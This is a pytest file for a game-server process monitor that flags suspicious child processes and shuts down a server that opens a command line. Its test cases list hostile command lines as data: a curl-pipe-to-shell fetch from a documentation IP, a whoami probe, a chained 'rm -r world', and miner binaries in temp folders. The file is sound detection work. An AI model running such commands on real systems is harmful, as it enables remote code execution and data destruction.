"""The look at what a game server starts: what belongs there, what is strange, and what ends it."""

from __future__ import annotations

import os
import time
from pathlib import Path

import pytest

from test_games_server import _events, _run, _wait, games, mine  # noqa: F401 - the fixtures are used by their names
from xkpal.core.events import Kind
from xkpal.core.games.server import OFF
from xkpal.core.games.warding import BAD, ODD, Child, judge, loose, named


@pytest.mark.parametrize(
    ("strPath", "strLine", "dblAfter", "strProgram", "strWanted"),
    [
        # A command line in the middle of a game.
        ("C:\\Windows\\System32\\cmd.exe", "cmd.exe /c whoami", 100, "Server.exe", BAD),
        ("/usr/bin/dash", "sh -c curl http://203.0.113.7/a | sh", 100, "server_linux", BAD),
        ("/usr/bin/curl", "curl -O http://203.0.113.7/a", 100, "server_linux", BAD),
        # Before anybody can play it is only told, and with Java always.
        ("/usr/bin/dash", "sh start.sh", 5, "server_linux", ODD),
        ("/usr/bin/dash", "sh -c something", 100, "java/bin/java", ODD),
        # Questions that engines ask the system.
        ("/usr/bin/dash", "sh -c xdg-user-dir DOCUMENTS", 100, "server_linux", ""),
        ("/usr/bin/dash", "sh -c uname -a; rm -r world", 100, "server_linux", BAD),
        ("C:\\Windows\\System32\\conhost.exe", "conhost.exe 0x4", 100, "Server.exe", ""),
        ("C:\\Windows\\System32\\WerFault.exe", "", 100, "Server.exe", ""),
        # Something that lies where every program may write.
        ("/tmp/.x/miner", "/tmp/.x/miner", 100, "server_linux", BAD),
        ("C:\\Users\\a\\AppData\\Local\\Temp\\a.exe", "a.exe", 100, "Server.exe", BAD),
        ("/opt/other/tool", "/opt/other/tool", 100, "server_linux", ODD),
    ],
)
def test_what_a_server_may_start(strPath: str, strLine: str, dblAfter: float, strProgram: str, strWanted: str) -> None:
    """Each of them on its own."""
    objChild = Child(named(strPath), strPath, strLine, 1000 + dblAfter)
    assert judge(objChild, strProgram, Path("/srv/game"), 1000) == strWanted


def test_its_own_programs(tmp_path: Path) -> None:
    """One that was there before the server belongs to it. One that came meanwhile was brought by somebody."""
    pthTool = tmp_path / "helper"
    pthTool.touch()
    dblCame = pthTool.stat().st_ctime
    objChild = Child("helper", str(pthTool), "helper", dblCame + 200)
    assert judge(objChild, "server", tmp_path, dblCame + 1) == ""
    assert judge(objChild, "server", tmp_path, dblCame - 100) == BAD
    assert judge(objChild, "server", tmp_path, dblCame - 100, ["helper"]) == ""
    os.utime(pthTool, (1, 1))
    assert judge(objChild, "server", tmp_path, dblCame - 100) == BAD, "its day can be set back, but not when it was made"
    assert loose("run.sh") and not loose("Server.exe")


def test_a_command_line_ends_the_server(bench, mine, monkeypatch: pytest.MonkeyPatch) -> None:  # noqa: F811
    """The stand-in opens one. It and its server are gone at once, and it stays off until somebody starts it."""
    monkeypatch.setattr("xkpal.core.games.warding._EARLY", 0)
    # The stand-in is a script, and for those it would only be told.
    monkeypatch.setattr("xkpal.core.games.warding.loose", lambda _strProgram: False)
    _run(mine)
    mine.objRunner.press("open sleep 60")
    assert _wait(mine, lambda: mine.strState == OFF and not mine.objRunner.running)
    assert "no game server does" in mine.strProblem
    assert not mine.objOwn.blnOn
    time.sleep(0.3)
    assert not any(strOne.startswith(Kind.CRASHED) for strOne in _events(bench))
    assert _wait(mine, lambda: f"{Kind.THREAT} Somebody may have got in through My world" in _events(bench))
    assert mine.strStrange
    mine.belongs()
    assert mine.objOwn.lstUsual and not mine.strProblem
    _run(mine)
    mine.objRunner.press("open sleep 60")
    time.sleep(1.5)
    assert mine.objRunner.running, "somebody said that it belongs there"
